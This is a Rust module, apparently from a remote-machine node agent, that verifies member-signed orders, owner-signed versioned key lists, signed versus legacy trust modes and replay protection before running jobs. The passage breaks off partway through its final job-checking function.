//! Member-signed commands (docs/MACHINES.md §10 phase 4, §9 #3 and #20–#22): what lets this machine tell a command a
//! member asked for from one the cloud made up.
//!
//! **An order** rides beside a risky message (a command job, a simulator action, a node update): a signature by the
//! member's own device key, the console's WebCrypto key that already signs every request, over
//!
//! ```text
//! pavilion-order-v1 \n <pavilion> \n <machine id or *> \n <kind> \n <digest> \n <at, ms> \n <nonce>
//! digest = b64url(sha256("pavilion-order-fields-v1\n<kind>\n" + for each field of the kind, in order:
//!                        "<name>=" + b64url(sha256(value)), joined by "\n"))
//! ```
//! (`gate/src/machine-orders.ts` is the same, and both sides test the same vectors.) The node rebuilds the digest from
//! the fields it is about to act on, so the Gate can carry an order but not change what it covers.
//!
//! **The key list** says which member keys this machine believes: `{t: "keys", payload, sigs}`, a JSON payload (its
//! exact bytes, base64url) signed by an owner's device key over `pavilion-keys-v1\n<payload>`. Versioned and never
//! rolled back: only a higher version replaces the one kept here (`keys.json`). The first list must be signed by the
//! owner pinned at join (state.json); after that only by an owner in the list this machine holds, so the Gate can't
//! slip in a key of its own. The list also says which kinds need an order (`require`), so switching the rule on is
//! itself an owner's signed act, and the Gate can't switch it off again (that would be an older version).
//!
//! **Two modes** (security audit 3 Dec 2026, H2; `pavilion-node status` says which). A machine joined by this version or
//! later is in **signed mode** from the start (`trust.json`, written at join): before any key list it takes command jobs
//! and simulator actions only when signed by the owner pinned at join (`DEFAULT_REQUIRE`, what the console asks for on a
//! first list), and its ceiling's job kinds default to `ceiling::DEFAULT_KINDS`. A machine joined earlier stays in **the
//! mode it had** (`Mode::Legacy`: with no list asking for it, and no `commands: signed` line in the root-owned ceiling, a
//! message without an order is taken as before, and every job kind runs) until an owner signs a new key list version
//! for it: the first list this node accepts after the update switches it to signed mode for good. Only this node writes
//! `trust.json`; nothing the Gate sends can switch a machine back.
//!
//! **The list kept here is trusted as written** (review of 30 Nov 2026): `keys.json` is this user's own 0600 file, written
//! by this node only after the list was checked when it came, so reading it back checks its shape, not its signatures
//! again (a list signed by an owner of the one before can't be re-checked without that one). A `keys.json` that is
//! there but can't be read fails closed: every kind needs an order and no key is believed, until it is fixed.
use crate::signing::{b64, sha256, unb64, verify_member};
use crate::state::{self, State};
use serde_json::{json, Value};
use std::collections::BTreeSet;
use std::path::PathBuf;

/// Each kind of order and the fields its digest covers, in order.
pub const KINDS: &[(&str, &[&str])] = &[
    // `grants`: the secrets the job may use and the hosts each may reach (grants_value), so the Gate can't add one to a
    // command a member signed (review of 30 Nov 2026).
    ("command", &["image", "cmd", "project", "grants"]),
    ("agent", &["repo", "branch", "base", "prompt", "harness"]),
    ("cli", &["image", "command", "argv"]),
    // `sha256` and `launch`: an install covers the build itself, not only its file id, so a Gate that swaps the file's
    // bytes (and the hash in its own envelope) is refused (review of 30 Nov 2026).
    ("sim", &["action", "device", "url", "asset", "app", "sha256", "launch"]),
    ("stop", &["job"]),
    ("update", &["version"]),
    // Updates an Owner sends to one machine (machine_update.rs): always signed, never for any machine.
    ("machine-update", &["items"]),
    // A person's Steward turn on a machine (docs/MACHINE-ACCESS.md §4c): checked by access.rs against the machine's
    // allow list, never required by a key list, and never for any machine.
    ("steward", &["prompt"]),
];
/// Fields a kind's digest covers only when the message carries them (not empty), after its fixed ones and in this
/// order (2 Dec 2026). Each is hashed on its own as every field is, `name=` + H(value) (the framing `pavilion-grant-v1`
/// uses inside a grant: no joined text two messages could share), and an order made before a field existed keeps its
/// digest: a command for a Linux sandbox signs exactly as before. `sandbox`: a command or agent job for a macOS VM
/// (`macos-vm`), so the Gate can't move signed work into another sandbox, nor out of one; `image`: the Xcode image an
/// agent job's macOS VM is cloned from (a command's image is a fixed field already). The same in
/// gate/src/machine-orders.ts ORDER_OPTIONAL and console/machine-orders.js OPTIONAL.
/// `private`: a job's private destinations (docs/PRIVATE-NETWORKS.md), sorted and joined by commas
/// (private_net::signed_value), so the Gate can't add a door into the company network to work a member signed.
pub const OPTIONAL: &[(&str, &[&str])] = &[("command", &["sandbox", "private"]), ("agent", &["sandbox", "image", "private"])];
/// The only sandbox a message may name: anything else runs in the node's default sandbox for its kind.
pub const SANDBOXES: &[&str] = &["macos-vm"];
/// The kinds a key list may require. Not `stop`: stopping can only end work, so a stop is never refused for lack of one.
pub const REQUIRABLE: &[&str] = &["command", "agent", "cli", "sim", "update"];
/// What a machine in signed mode requires before any key list says otherwise: what members ask for themselves, which the
/// console signs (gate/src/machine-orders.ts DEFAULT_REQUIRE). Agent and CLI jobs are written by the pavilion for tasks
/// and connectors, so no person signs them; they are bounded by the ceiling's job kinds and run sandboxed.
pub const DEFAULT_REQUIRE: &[&str] = &["command", "sim"];
pub const ROLES: &[&str] = &["viewer", "operator", "approver", "owner"];
/// The kinds an order may name any machine for (`*`): ones that run no code a member wrote. A signed command, agent or
/// CLI job names the one machine it runs on, so a compromised Gate can't run one signed order on every machine.
pub const ANY_MACHINE: &[&str] = &["sim", "update", "stop"];
/// The least role a member needs for each kind (the Gate asks the same of the request).
pub fn min_role(kind: &str) -> &'static str {
    match kind { "command" | "update" | "machine-update" | "watch-mac" => "owner", "watch" => "viewer", "agent" => "approver", "steward" => "operator", _ => "operator" }
}
pub(crate) fn rank(role: &str) -> usize { ROLES.iter().position(|r| *r == role).unwrap_or(0) }

/// An order is good for a day after it was made (a queued job waits), and may be at most 5 minutes in the future.
pub const MAX_AGE_MS: u64 = 24 * 3600 * 1000;
pub const FUTURE_MS: u64 = 5 * 60 * 1000;
pub const MAX_KEYS: usize = 500;
/// How far a new list's version may jump past the one held (or past 0 for the first): a Gate that got one list signed
/// at version 2^53 − 1 would leave no number after it (review of 30 Nov 2026). The console signs held + 1.
pub const MAX_VERSION_STEP: u64 = 1000;
/// The largest whole number JavaScript holds exactly: the console and the Gate count versions in it.
pub const MAX_SAFE: u64 = (1 << 53) - 1;

/* ================================================================ the digest and the signed words */

pub fn digest(kind: &str, fields: &[(&str, String)]) -> String {
    let mut s = format!("pavilion-order-fields-v1\n{kind}");
    for (k, v) in fields { s.push('\n'); s.push_str(k); s.push('='); s.push_str(&b64(&sha256(v.as_bytes()))); }
    b64(&sha256(s.as_bytes()))
}
pub fn message(pavilion: &str, machine: &str, kind: &str, digest: &str, at: u64, nonce: &str) -> String {
    format!("pavilion-order-v1\n{pavilion}\n{machine}\n{kind}\n{digest}\n{at}\n{nonce}")
}
/// An argument list as one field value: each argument hashed, joined by commas (no quoting rules to agree on).
pub fn argv_value(argv: &[String]) -> String { argv.iter().map(|a| b64(&sha256(a.as_bytes()))).collect::<Vec<_>>().join(",") }
/// A job's grants as one field value, framed so no two grant lists read the same (review of 30 Nov 2026, H1: a joined
/// `secret@hosts/as/header` let one grant with `;` in its header pass for two). Each field is hashed on its own and each
/// grant is hashed on its own, as `argv_value` hashes each argument:
///
/// ```text
/// grant  = b64url(sha256("pavilion-grant-v1\nsecret=" + H(secret) + "\nhosts=" + sorted(H(host)).join(",")
///                        + "\nas=" + H(as or "bearer") + "\nheader=" + H(header or "")))
/// grants = sorted(grant).join(",")        (empty for none; H(x) = b64url(sha256(x)); sorted in byte order)
/// ```
/// The same as `grantsValue` in gate/src/machine-orders.ts, console/machine-orders.js and the iPhone app's
/// MachineOrders.swift, with shared vectors.
pub fn grants_value(grants: &Value) -> String {
    let h = |s: &str| b64(&sha256(s.as_bytes()));
    let mut gs: Vec<String> = grants.as_array().into_iter().flatten().map(|g| {
        let mut hosts: Vec<String> = g["hosts"].as_array().into_iter().flatten().map(|x| h(x.as_str().unwrap_or_default())).collect();
        hosts.sort();
        let how = g["as"].as_str().filter(|a| !a.is_empty()).unwrap_or("bearer");
        h(&format!("pavilion-grant-v1\nsecret={}\nhosts={}\nas={}\nheader={}", h(g["secret"].as_str().unwrap_or_default()), hosts.join(","), h(how), h(g["header"].as_str().unwrap_or_default())))
    }).collect();
    gs.sort();
    gs.join(",")
}

/// Whether every grant of a signed command is in the Gate's own character sets (machine-orders.ts GRANT_*): a secret
/// `[A-Za-z0-9_.-]{1,64}`, hosts `[A-Za-z0-9.*:-]{1,253}`, `as` `[a-z0-9-]{1,20}` and a header `[A-Za-z0-9-]{1,80}` when
/// said, nothing but strings. The phone signs nothing else; a grant outside them is one no member was shown plainly, so
/// a signed command carrying one is refused (H1, review of 30 Nov 2026). Err says which, in words.
pub fn grant_fields_ok(grants: &Value) -> Result<(), String> {
    fn set(s: &str, max: usize, ok: fn(char) -> bool) -> bool { !s.is_empty() && s.chars().count() <= max && s.chars().all(ok) }
    fn opt(v: &Value, max: usize, ok: fn(char) -> bool) -> bool { match v { Value::Null => true, Value::String(s) => s.is_empty() || set(s, max, ok), _ => false } }
    let list = match grants { Value::Null => return Ok(()), Value::Array(a) => a, _ => return Err("its grants aren't a list".into()) };
    for g in list {
        let secret = g["secret"].as_str().unwrap_or_default();
        if !set(secret, 64, |c| c.is_ascii_alphanumeric() || "_.-".contains(c)) { return Err("a grant names its secret with characters a secret's name doesn't have".into()); }
        let hosts_ok = g["hosts"].as_array().map_or(false, |a| a.iter().all(|x| x.as_str().map_or(false, |x| set(x, 253, |c| c.is_ascii_alphanumeric() || ".*:-".contains(c)))));
        if !hosts_ok { return Err(format!("{secret}'s hosts have characters a host name doesn't have")); }
        if !opt(&g["as"], 20, |c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-') { return Err(format!("how {secret} is added isn't one plain word")); }
        if !opt(&g["header"], 80, |c| c.is_ascii_alphanumeric() || c == '-') { return Err(format!("{secret}'s header isn't a plain header name")); }
    }
    Ok(())
}

/// The fields of a kind, read from a message's JSON: each named field as a string (missing reads as empty), then each of
/// the kind's OPTIONAL fields that is there and not empty.
pub fn fields_of(kind: &str, v: &Value) -> Vec<(&'static str, String)> {
    let names = KINDS.iter().find(|(k, _)| *k == kind).map(|(_, f)| *f).unwrap_or(&[]);
    let read = |x: &Value| match x { Value::String(s) => s.clone(), Value::Array(a) => argv_value(&a.iter().map(|e| e.as_str().unwrap_or_default().to_string()).collect::<Vec<_>>()), Value::Null => String::new(), o => o.to_string() };
    let mut out: Vec<(&'static str, String)> = names.iter().map(|n| (*n, read(&v[*n]))).collect();
    for n in OPTIONAL.iter().find(|(k, _)| *k == kind).map(|(_, f)| *f).unwrap_or(&[]) {
        let s = if *n == "private" { crate::private_net::signed_value(v) } else { read(&v[*n]) };
        if !s.is_empty() { out.push((*n, s)); }
    }
    out
}
/// The sandbox a job names, checked: none (the kind's default), or one of SANDBOXES. Err in words for anything else, so
/// a job never runs somewhere other than where it (and any signature over it) said.
pub fn sandbox_of(env: &Value) -> Result<Option<&str>, String> {
    match &env["sandbox"] {
        Value::Null => Ok(None),
        Value::String(s) if s.is_empty() => Ok(None),
        Value::String(s) if SANDBOXES.contains(&s.as_str()) => Ok(Some(s.as_str())),
        _ => Err("it names a sandbox this node doesn't know".into()),
    }
}

/* ================================================================ the key list */

#[derive(Clone, Debug, PartialEq)]
pub struct Key { pub id: String, pub alg: String, pub public: String, pub role: String, pub name: String }

#[derive(Clone, Debug, PartialEq)]
pub struct KeyList { pub version: u64, pub keys: Vec<Key>, pub require: BTreeSet<String>, pub payload: String, pub sigs: Value }

/// base64url(SHA-256("<alg>:" + raw public key)), 22 characters, as the Gate and the console compute a key id.
pub fn key_id_of(alg: &str, public_b64: &str) -> Option<String> {
    let raw = unb64(public_b64).ok()?;
    let ok = match alg { "Ed25519" => raw.len() == 32, "P-256" => raw.len() == 65 && raw[0] == 4, _ => false };
    if !ok { return None; }
    let mut b = format!("{alg}:").into_bytes();
    b.extend_from_slice(&raw);
    Some(b64(&sha256(&b))[..22].to_string())
}

/// The keys an order or a list may be signed with when this machine has no list yet: the owner pinned at join.
pub(crate) fn pinned(st: &State) -> Vec<Key> {
    if st.owner_key_id.is_empty() || st.owner_public_key.is_empty() { return vec![]; }
    vec![Key { id: st.owner_key_id.clone(), alg: st.owner_alg.clone(), public: st.owner_public_key.clone(), role: "owner".into(), name: "the owner who confirmed this machine".into() }]
}

/// Checks a key list from the Gate against what this machine holds. Ok: the list to keep. Err: why it was refused.
pub fn accept_list(payload: &str, sigs: &Value, current: Option<&KeyList>, st: &State) -> Result<KeyList, String> {
    let (version, keys, require) = parse_list(payload, st)?;
    let held = current.map_or(0, |c| c.version);
    if let Some(c) = current {
        if version < c.version { return Err(format!("version {version} is older than the list this machine holds ({}): refused, a list is never rolled back", c.version)); }
        if version == c.version {
            if payload == c.payload { return Err("already held".into()); }
            return Err(format!("a different list with the same version {version}: refused"));
        }
    }
    // A version far past the held one would use up the numbers after it (review of 30 Nov 2026).
    if version > held + MAX_VERSION_STEP { return Err(format!("version {version} jumps more than {MAX_VERSION_STEP} past the list this machine holds ({held}): refused")); }
    // Who may sign it: an owner of the list held now, or before any list, the owner pinned at join.
    let trusted: Vec<Key> = match current { Some(c) => c.keys.iter().filter(|k| k.role == "owner").cloned().collect(), None => pinned(st) };
    if trusted.is_empty() { return Err("this machine knows no owner key to check a key list with (it was joined without one)".into()); }
    let msg = format!("pavilion-keys-v1\n{payload}");
    let signed_by = sigs.as_array().into_iter().flatten().take(20).find_map(|s| {
        let (kid, sig) = (s["key"].as_str()?, s["sig"].as_str()?);
        let k = trusted.iter().find(|k| k.id == kid)?;
        verify_member(&k.alg, &k.public, &msg, sig).then(|| k.id.clone())
    });
    if signed_by.is_none() { return Err("the key list isn't signed by an owner this machine trusts".into()); }
    Ok(KeyList { version, keys, require, payload: payload.into(), sigs: sigs.clone() })
}

/// A list's payload read and checked for shape: this pavilion, a version, keys that match their ids, roles, at least one
/// owner, requirements this node knows. No signature: that is accept_list's, when the list comes.
fn parse_list(payload: &str, st: &State) -> Result<(u64, Vec<Key>, BTreeSet<String>), String> {
    if payload.len() > 200_000 { return Err("the key list is too long".into()); }
    let p: Value = unb64(payload).ok().and_then(|b| serde_json::from_slice(&b).ok()).ok_or("the key list can't be read")?;
    if p["v"] != 1 || p["t"] != "pavilion-keys" { return Err("not a key list this node knows".into()); }
    if p["pavilion"] != st.pavilion.as_str() { return Err("a key list for another pavilion".into()); }
    let version = p["version"].as_u64().filter(|v| *v >= 1).ok_or("the key list has no version")?;
    if version > MAX_SAFE { return Err(format!("version {version} is past the largest a list may have")); }
    let mut keys = Vec::new();
    let mut ids = BTreeSet::new();
    for k in p["keys"].as_array().ok_or("the key list has no keys")?.iter().take(MAX_KEYS + 1) {
        let (alg, public, id, role) = (k["alg"].as_str().unwrap_or_default(), k["pub"].as_str().unwrap_or_default(), k["id"].as_str().unwrap_or_default(), k["role"].as_str().unwrap_or_default());
        if key_id_of(alg, public).as_deref() != Some(id) { return Err(format!("a key in the list doesn't match its id ({})", id.chars().take(24).collect::<String>())); }
        if !ROLES.contains(&role) { return Err(format!("{role:?} isn't a role")); }
        if !ids.insert(id.to_string()) { return Err("a key appears twice in the list".into()); }
        keys.push(Key { id: id.into(), alg: alg.into(), public: public.into(), role: role.into(), name: k["name"].as_str().unwrap_or("").chars().take(80).collect() });
    }
    if keys.len() > MAX_KEYS { return Err(format!("more than {MAX_KEYS} keys")); }
    // A list with no owner would lock every owner out of this machine for good.
    if !keys.iter().any(|k| k.role == "owner") { return Err("the key list has no owner in it".into()); }
    let mut require = BTreeSet::new();
    for r in p["require"].as_array().into_iter().flatten() {
        let r = r.as_str().unwrap_or_default();
        if !REQUIRABLE.contains(&r) { return Err(format!("{r:?} isn't something a key list can require")); }
        require.insert(r.to_string());
    }
    Ok((version, keys, require))
}

fn list_path() -> PathBuf { state::dir().join("keys.json") }

/// The key list kept on disk.
#[derive(Clone, Debug, PartialEq)]
pub enum Kept { None, List(KeyList), Damaged(String) }

/// Reads `keys.json` back. It is this user's own 0600 file, written by `incoming` only after the list was checked, so it
/// is trusted as written: its shape is checked, not its signatures. (Checking them again against the owners the list
/// names itself refused every list whose signer had removed or demoted themselves: required() then read false, the
/// pinned owner was trusted again and an old list could be replayed; review of 30 Nov 2026.) A file that is there but
/// can't be read is `Damaged`, and the node fails closed.
pub fn load_list(st: &State) -> Kept {
    load_list_at(&list_path(), st)
}
pub fn load_list_at(path: &std::path::Path, st: &State) -> Kept {
    let bytes = match std::fs::read(path) {
        Ok(b) => b,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Kept::None,
        Err(e) => return Kept::Damaged(format!("keys.json can't be read ({e})")),
    };
    let Ok(v) = serde_json::from_slice::<Value>(&bytes) else { return Kept::Damaged("keys.json isn't JSON".into()) };
    let Some(payload) = v["payload"].as_str() else { return Kept::Damaged("keys.json has no list in it".into()) };
    match parse_list(payload, st) {
        Ok((version, keys, require)) => Kept::List(KeyList { version, keys, require, payload: payload.into(), sigs: v["sigs"].clone() }),
        Err(why) => Kept::Damaged(format!("keys.json: {why}")),
    }
}
fn save_list(l: &KeyList) -> anyhow::Result<()> {
    std::fs::create_dir_all(state::dir())?;
    save_list_at(&list_path(), l)
}
pub fn save_list_at(path: &std::path::Path, l: &KeyList) -> anyhow::Result<()> {
    state::write_private(&path.to_path_buf(), &serde_json::to_vec_pretty(&json!({ "version": l.version, "payload": l.payload, "sigs": l.sigs }))?)
}

/* ================================================================ the rule this machine follows */

/* ================================================================ the mode: signed, or as before */

/// Which rule a machine follows when nothing else says (module docs, "Two modes").
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Mode { Legacy, Signed }
impl Mode {
    pub fn word(self) -> &'static str { match self { Mode::Legacy => "as-before", Mode::Signed => "signed" } }
}
fn trust_path() -> PathBuf { state::dir().join("trust.json") }
/// The mode kept in `trust.json` (this user's own 0600 file, written only by this node). Missing: joined before signed
/// mode existed. Any file there, even one that can't be read, counts as signed: the stricter rule.
pub fn mode() -> Mode {
    // Tests never read this computer's own node folder: as before, unless a test says otherwise on its own thread.
    #[cfg(test)]
    return TEST_MODE.with(|m| m.get()).unwrap_or(Mode::Legacy);
    #[allow(unreachable_code)]
    mode_at(&trust_path())
}
#[cfg(test)]
thread_local! { pub static TEST_MODE: std::cell::Cell<Option<Mode>> = const { std::cell::Cell::new(None) }; }
pub fn mode_at(path: &std::path::Path) -> Mode {
    match std::fs::symlink_metadata(path) {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Mode::Legacy,
        _ => Mode::Signed,
    }
}
/// Switches this machine to signed mode for good: at join, and when an owner's key list is accepted. `why` in words.
pub fn set_signed(why: &str) -> anyhow::Result<()> {
    std::fs::create_dir_all(state::dir())?;
    set_signed_at(&trust_path(), why)
}
pub fn set_signed_at(path: &std::path::Path, why: &str) -> anyhow::Result<()> {
    if mode_at(path) == Mode::Signed { return Ok(()); }
    state::write_private(&path.to_path_buf(), &serde_json::to_vec_pretty(&json!({ "mode": "signed", "since": now_ms(), "why": why }))?)
}

#[derive(Clone, Debug, Default)]
pub struct Policy {
    /// Signed mode (`Mode::Signed`): before any list, `DEFAULT_REQUIRE` is required, signed by the pinned owner.
    pub signed: bool,
    pub list: Option<KeyList>,
    /// `commands: signed` in the root-owned ceiling: every requirable kind needs an order, whatever the list says.
    pub local_all: bool,
    /// keys.json is there but can't be read: every requirable kind needs an order, and no key is believed.
    pub damaged: Option<String>,
    /// The owner key id pinned at join, reported so the console can check the first list against it.
    pub owner_key: String,
}
impl Policy {
    pub fn now(st: &State) -> Policy { Policy::from_kept(load_list(st), ceiling_wants_signed(), st).with_mode(mode()) }
    pub fn from_kept(kept: Kept, local_all: bool, st: &State) -> Policy {
        let (list, damaged) = match kept { Kept::None => (None, None), Kept::List(l) => (Some(l), None), Kept::Damaged(why) => (None, Some(why)) };
        Policy { signed: false, list, damaged, local_all, owner_key: st.owner_key_id.clone() }
    }
    pub fn with_mode(mut self, m: Mode) -> Policy { self.signed = m == Mode::Signed; self }
    pub fn mode(&self) -> Mode { if self.signed { Mode::Signed } else { Mode::Legacy } }
    pub fn required(&self, kind: &str) -> bool {
        REQUIRABLE.contains(&kind) && (self.local_all || self.damaged.is_some()
            || self.list.as_ref().map_or(self.signed && DEFAULT_REQUIRE.contains(&kind), |l| l.require.contains(kind)))
    }
    /// Whether anything at all needs an order here.
    pub fn any_required(&self) -> bool { REQUIRABLE.iter().any(|k| self.required(k)) }
    fn keys(&self, st: &State) -> Vec<Key> {
        // A damaged keys.json: which owners this machine trusts is unknown, so none is believed (fail closed).
        if self.damaged.is_some() { return vec![]; }
        self.list.as_ref().map(|l| l.keys.clone()).unwrap_or_else(|| pinned(st))
    }
    /// What `pavilion-node status` and the inventory say.
    pub fn describe(&self) -> Value {
        let req: BTreeSet<String> = REQUIRABLE.iter().filter(|k| self.required(k)).map(|s| s.to_string()).collect();
        // `mode`: "signed" or "as-before" (an older Gate ignores it; the console asks an owner to sign for "as-before").
        json!({ "mode": self.mode().word(), "keys_version": self.list.as_ref().map(|l| l.version), "keys": self.list.as_ref().map(|l| l.keys.len()), "required": req, "local": self.local_all,
            "owner_key": if self.owner_key.is_empty() { Value::Null } else { json!(self.owner_key) }, "damaged": self.damaged })
    }
}

/// `commands: signed` at the left edge of the ceiling file. It can only make the node stricter, so it is honoured even
/// from a file the node wouldn't trust for anything that lets more through.
fn ceiling_wants_signed() -> bool {
    crate::ceiling::read(&crate::ceiling::path()).map(|t| ceiling_line(&t, "commands").as_deref() == Some("signed")).unwrap_or(false)
}
/// A top-level `key: value` line of the ceiling (comments after ` #` dropped).
pub fn ceiling_line(text: &str, key: &str) -> Option<String> {
    text.trim_start_matches('\u{feff}').lines().filter(|l| !l.starts_with(' ') && !l.starts_with('\t') && !l.trim_start().starts_with('#'))
        .filter_map(|l| l.split(" #").next()?.split_once(':')).find(|(k, _)| k.trim() == key).map(|(_, v)| v.trim().to_string())
}

/// What came of an order.
#[derive(Debug, PartialEq)]
pub enum Verdict { Signed { key: String, name: String }, Unsigned }
impl Verdict {
    pub fn by(&self) -> Option<String> { match self { Verdict::Signed { name, key } => Some(if name.is_empty() { key.clone() } else { name.clone() }), Verdict::Unsigned => None } }
}

/// Checks a message's order. Err (refuse, with why) when the kind needs an order and this one doesn't hold, or when an
/// order from a key this machine knows has a signature that doesn't match (someone changed what was signed).
/// `seen(nonce, until_ms)`: true the first time a nonce is used, so an order works once on this machine.
pub fn check(policy: &Policy, st: &State, kind: &str, fields: &[(&str, String)], order: &Value, now_ms: u64, seen: &mut dyn FnMut(&str, u64) -> bool) -> Result<Verdict, String> {
    check_from(policy, st, kind, min_role(kind), fields, order, now_ms, seen)
}
/// `check` with the least role named: only for a caller that then gives less to a member below the kind's own (viewer.rs).
#[allow(clippy::too_many_arguments)]
pub fn check_from(policy: &Policy, st: &State, kind: &str, least: &str, fields: &[(&str, String)], order: &Value, now_ms: u64, seen: &mut dyn FnMut(&str, u64) -> bool) -> Result<Verdict, String> {
    let required = policy.required(kind);
    let what = match kind { "command" => "command jobs", "agent" => "agent jobs", "cli" => "command-line connector jobs", "sim" => "simulator actions", "update" | "machine-update" => "updates", "stop" => "stops", "steward" => "Steward turns", "watch" | "watch-mac" => "viewers", _ => "this" };
    let need = |why: &str| -> Result<Verdict, String> {
        if !required { return Ok(Verdict::Unsigned); }
        let fix = policy.damaged.as_ref().map(|d| format!(" ({d}: until it is fixed this machine believes no key; pavilion-node status says how)")).unwrap_or_default();
        Err(format!("this machine takes {what} only when a member's device signed them, and {why}{fix}"))
    };
    if order.is_null() { return need("this one wasn't signed"); }
    let (Some(kid), Some(at), Some(nonce), Some(sig), Some(machine)) = (order["key"].as_str(), order["at"].as_u64(), order["nonce"].as_str(), order["sig"].as_str(), order["machine"].as_str())
        else { return need("its signature can't be read") };
    if order["v"] != 1 || nonce.len() < 16 || nonce.len() > 64 { return need("its signature can't be read"); }
    if machine != st.machine && machine != "*" { return need("it was signed for another machine"); }
    if machine == "*" && !ANY_MACHINE.contains(&kind) { return need("it was signed for any machine, and a signed job names the one it runs on"); }
    let keys = policy.keys(st);
    let Some(k) = keys.iter().find(|k| k.id == kid) else { return need("it was signed by a device this machine doesn't know yet (an owner signs the new key list in Machines)") };
    let msg = message(&st.pavilion, machine, kind, &digest(kind, fields), at, nonce);
    // A known key whose signature doesn't match: what was signed was changed on the way. Refused whatever the rule.
    if !verify_member(&k.alg, &k.public, &msg, sig) { return Err(format!("the signature by {} doesn't match this {}: it was changed after it was signed", if k.name.is_empty() { &k.id } else { &k.name }, kind)); }
    // Too low a role is no better than no order: refused only where one is required (the Gate drops it the same way).
    if rank(&k.role) < rank(least) { return need(&format!("{} is {} here; {what} need {}", if k.name.is_empty() { &k.id } else { &k.name }, k.role, least)); }
    if at > now_ms + FUTURE_MS { return need("it was signed in the future (check this computer's clock)"); }
    if now_ms > at + MAX_AGE_MS { return need("it was signed more than a day ago"); }
    if !seen(&format!("{kid}:{nonce}"), at + MAX_AGE_MS) { return need("it was used once already"); }
    Ok(Verdict::Signed { key: k.id.clone(), name: k.name.clone() })
}

/// What a file of used ids holds: nothing when it isn't there yet. One that can't be read or is damaged is an error, not
/// "nothing used yet": an order or a device action could run a second time (audit of 21 Dec 2026).
pub fn used(path: &std::path::Path) -> Result<serde_json::Map<String, Value>, String> {
    let bad = |e: String| format!("{} can't be read ({e}), so nothing signed is taken: it may have been used already. Delete that file to start over", path.display());
    match std::fs::read(path) {
        Ok(b) => serde_json::from_slice(&b).map_err(|e| bad(e.to_string())),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(Default::default()),
        Err(e) => Err(bad(e.to_string())),
    }
}
/// The nonces of orders used on this machine, kept until they could no longer be used anyway (`orders-seen.json`).
pub fn seen_store() -> impl FnMut(&str, u64) -> bool {
    move |id: &str, until_ms: u64| {
        static LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());
        let _g = LOCK.lock().unwrap_or_else(|p| p.into_inner());
        let path = state::dir().join("orders-seen.json");
        let mut m = match used(&path) { Ok(m) => m, Err(e) => { eprintln!("orders: {e}"); return false; } };
        if m.contains_key(id) { return false; }
        let now = now_ms();
        m.retain(|_, v| v.as_u64().unwrap_or(0) > now);
        m.insert(id.into(), json!(until_ms));
        // Failing to remember it means it could be used twice: refuse rather than run it.
        state::write_private(&path, &serde_json::to_vec(&m).unwrap_or_default()).is_ok()
    }
}
pub fn now_ms() -> u64 { std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_millis() as u64 }

/// The order check for a job envelope (link.rs). Ok(Some(who)) for a signed one, Ok(None) for an unsigned one allowed.
pub fn check_job(st: &State, env: &Value) -> Result<Option<String>, String> {
    let keys = load_list(st);
    let held = crate::access::load(st);
    let policy = Policy::from_kept(keys.clone(), ceiling_wants_signed(), st).with_mode(mode());
    check_job_full(&policy, &held, crate::access::paused_here().as_ref(), &keys, st, env, now_ms(), &mut seen_store())
}
/// The fields an agent job's order covers, read from its envelope.
/// A macOS VM agent job also covers its sandbox and the image it is cloned from (OPTIONAL); any other reads as before.
pub fn agent_fields(env: &Value) -> Vec<(&'static str, String)> {
    let vm = env["sandbox"].as_str().filter(|s| !s.is_empty());
    fields_of("agent", &json!({ "repo": env["repo"], "branch": env["branch"], "base": env["base"], "prompt": env["prompt"], "harness": env["harness"].as_str().unwrap_or("claude-code"),
        "sandbox": vm, "image": if vm.is_some() { env["image"].clone() } else { Value::Null },
        // Its private destinations (docs/PRIVATE-NETWORKS.md): a signature covers them too, so none can be added after it.
        "private": env["private"] }))
}
/// check_job_with, and the machine's allow list (access.rs, docs/MACHINE-ACCESS.md §7) for agent jobs: on a personal
/// list it decides who may run them (signed by someone it allows, or with `gate_word` the Gate's word), and a local
/// rule asking for signed agent jobs still refuses an unsigned one. No list, or a team list: check_job_with, as before.
/// The local pause of the person at the machine (`here`) refuses every agent job, and work from
/// members' own agents.
#[allow(clippy::too_many_arguments)]
pub fn check_job_full(policy: &Policy, held: &crate::access::Held, here: Option<&crate::access::HerePause>, keys: &Kept, st: &State, env: &Value, now: u64, seen: &mut dyn FnMut(&str, u64) -> bool) -> Result<Option<String>, String> {
    if env["kind"] == "agent" {
        if let Some(r) = crate::access::check_agent_job(held, here, keys, st, &agent_fields(env), &env["order"], policy.required("agent"), now, seen) { return r; }
    }
    if env["kind"] == "remote" && here.is_some() { return Err(crate::access::HERE_WORDS.into()); }
    check_job_with(policy, st, env, now, seen)
}
/// check_job with its rule, clock and nonce store given (the tests). Only a `command` job is checked as a command: a
/// `remote` job's `what` and `bring` aren't in a command's digest, so no order covers one (review of 30 Nov 2026).
pub fn check_job_with(policy: &Policy, st: &State, env: &Value, now: u64, seen: &mut dyn FnMut(&str, u64) -> bool) -> Result<Option<String>, String> {
    let kind = env["kind"].as_str().unwrap_or_default();
    // A sandbox this node doesn't know is refused for every kind, signed or not: it would otherwise run in the default one.
    sandbox_of(env).map_err(|why| format!("this job was refused: {why}"))?;
    let fields = match kind {
        "cli" => fields_of("cli", &json!({ "image": env["image"], "command": env["cli"]["command"], "argv": env["cli"]["argv"] })),
        "agent" => agent_fields(env),
        "command" => {
            // A signed command whose grants hold anything but the Gate's own characters is refused, whatever the rule:
            // what a member was shown can't have been all of it (H1, review of 30 Nov 2026).
            if !env["order"].is_null() { grant_fields_ok(&env["grants"]).map_err(|why| format!("this signed command was refused: {why}"))?; }
            fields_of("command", &json!({ "image": env["image"], "cmd": env["cmd"], "project": env["project"], "grants": grants_value(&env["grants"]), "sandbox": env["sandbox"], "private": env["private"] }))
        }
        // Work a member's own agent sent: an agent wrote it, not a person on a device, so nobody can sign it. Where
        // command jobs need a signature it is refused, in words; where nothing does, it runs as before.
        "remote" => return if policy.required("command") {
            Err("this machine takes command jobs only when a person signed them on their own device, and work from members' own agents can't be signed that way (an agent wrote it, not a person), so it is refused here".into())
        } else { Ok(None) },
        // A kind no order covers: refused wherever anything needs a signature.
        other => return if policy.any_required() {
